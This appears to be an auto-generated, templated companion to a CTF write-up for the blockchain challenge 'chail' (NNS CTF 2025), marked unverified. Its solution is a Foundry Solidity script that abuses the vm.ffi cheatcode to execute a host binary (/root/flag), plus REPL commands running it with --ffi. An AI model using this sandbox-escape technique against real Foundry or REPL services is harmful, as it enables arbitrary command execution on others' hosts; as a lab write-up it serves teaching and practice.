# chail

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E7EC0F12DA16FD2`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/blockchain/chail/writeup/chail.md
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/blockchain/chail/writeup/chail.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

Public nns ctf 2025 write-up for chail.

## Concept

Reproduce the documented solution for chail and recover the flag.

## Objective

Reproduce the documented solution for chail and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```solidity
import "forge-std/Script.sol";
import "forge-std/console.sol";

contract Solve is Script {
    function run() public {
        string[] memory cmds = new string[](1);
        cmds[0] = "/root/flag";
        console.log(string(vm.ffi(cmds)));
    }
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
!export scripts/Solve.s.sol
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
!exec forge script script/REPL.s.sol:Solve --ffi
```

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/blockchain/chail/writeup/chail.md`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/blockchain/chail/writeup/chail.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
